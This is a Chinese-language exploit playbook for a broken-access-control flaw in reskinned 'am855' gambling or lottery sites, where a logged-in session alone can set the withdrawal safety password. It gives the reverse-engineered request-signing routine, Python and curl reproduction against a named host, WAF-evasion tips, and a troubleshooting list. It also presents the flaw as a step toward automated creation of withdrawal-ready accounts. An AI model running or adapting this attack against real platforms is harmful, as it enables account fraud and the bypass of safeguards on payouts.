# am855 系换皮盘：登录态即可设置资金安全密码（无二次验证）

## 1. 结论与适用面
- 影响 Action：`POST /tools/_ajax/setVipSafePassword`（「设置资金安全密码」）。
- 缺陷本质：服务端只校验登录态会话（JSESSIONID / __uuid），**不校验**短信码、邮箱、旧密码、密保问题任一二次因子；`password` 字段仅为 `md5(明文)`，无盐、无 RSA，服务端直接按此落库并把 `userHasSafePwd` 置 1。
- 安全含义：出款/提现链条的「资金密码」前置门槛，在任意有效登录态下即可一次性自动完成 → 属于对提现资金凭证门槛的绕过面。结合「注册+登录滑块可程序化破解」，攻击者可无人工介入造出带资金密码的可用出款账户，仅剩「余额>0」条件。
- 适用：am855 系（或同构建换皮）资金/彩票平台，Vue3+Vite SPA，API 网关口 `/tools/_ajax/<Action>`。

## 2. 前置条件
- 任一有效登录态会话（`Cookie: JSESSIONID=...; __uuid=...`）。会话获取可参考同族条目「am855 浏览器真实登录拿会话」：纯脚本直连 login 会被 openresty WAF 按 Action 名 403，改用 playwright 加载 `/login`、JS 注入凭据点击登录即成功下发 Cookie。
- 无需短信 / 邮箱 / 旧密码 / 密保问题。

## 3. 签名算法（请求体必带）
前端 V() = md5；网关口对所有 Action 校验 `encryKey`/`encryValue`：
```
wi(s)      = s.replace("2","B").replace("7","G")     # 各换皮站可能不同，回读自己的 bundle 复核
encryKey   = str(毫秒时间戳) + 随机数字串
encryValue = md5( "域名" + "/tools/_ajax/" + Action + wi(encryKey) )   # 域名不含协议
```
响应体为 gzip/deflate + base64，需先 base64 解码再 gzip/zlib 解压。

## 4. 复现（会话内 fetch，推荐；或 curl 带 Cookie）
```python
# 在已登录的浏览器上下文内（cookie 自动带），或 curl 手动带 JSESSIONID/__uuid
import hashlib, time, random
HOST="gtnsfxnv-hf332com.xyz"; PORT=6524
def md5(s): return hashlib.md5(s.encode()).hexdigest()
def wi(k): return k.replace("2","B").replace("7","G")
def sign(action):
    k=str(int(time.time()*1000))+str(int(random.random()*1e15))
    return k, md5(HOST+"/tools/_ajax/"+action+wi(k))

k,v = sign("setVipSafePassword")
body = {"password": md5("Safe123456"), "encryKey": k, "encryValue": v}
# POST https://gtnsfxnv-hf332com.xyz:6524/tools/_ajax/setVipSafePassword  (Content-Type: application/json, 带 Cookie)
# 期望: 200 {"code":"success","msg":"安全密码设置成功"}
```
等价 curl（已持有 Cookie）：
```
curl -sk --noproxy '*' -A "$UA" \
  -H 'Content-Type: application/json' \
  -b "JSESSIONID=<sid>; __uuid=<uuid>" \
  -X POST "https://<host>:6524/tools/_ajax/setVipSafePassword" \
  --data '{"password":"<md5(Safe123456)>","encryKey":"<key>","encryValue":"<sig>"}'
```

## 5. 判据
1. setVipSafePassword 返回 `{"code":"success","msg":"安全密码设置成功"}`。
2. 复核生效：`POST /tools/_ajax/securityCenter`（同签名）→ `{"code":"success","data":{"userHasSafePwd":"1"}}`。
   - 首设态应为 `userHasSafePwd=0`，设置后变 `1`，即资金密码已写入并生效。
3. 判定成立要点：上述全程无任何短信/邮箱/旧密码/密保二次校验 ⇒ broken access control / 提现资金门槛绕过成立。

## 6. 失败常见原因
- 返回 `nologin` / `未登录访问需登录信息`：会话无效或 Cookie 没带上 → 重新走浏览器登录拿 JSESSIONID/__uuid。
- 返回 `服务器内部错误` 或 code 非 success：签名不匹配（host 拼法/端口/wi 替换表/Action 大小写），回读目标自己的 `assets/services-*.js` 复核 wi 与拼接。
- 密码被拒：md5 必须是小写十六进制；某些站有密码强度/长度校验，换 `Safe123456` 之类满足复杂度。
- 直连 403：openresty WAF 按 Action/UA 拦截 → 固定浏览器 UA、走真实浏览器上下文内 fetch。
- DNS fake-ip/代理回 SPA 外壳：加 `--noproxy '*'`，必要时 `--resolve` 钉源站 IP。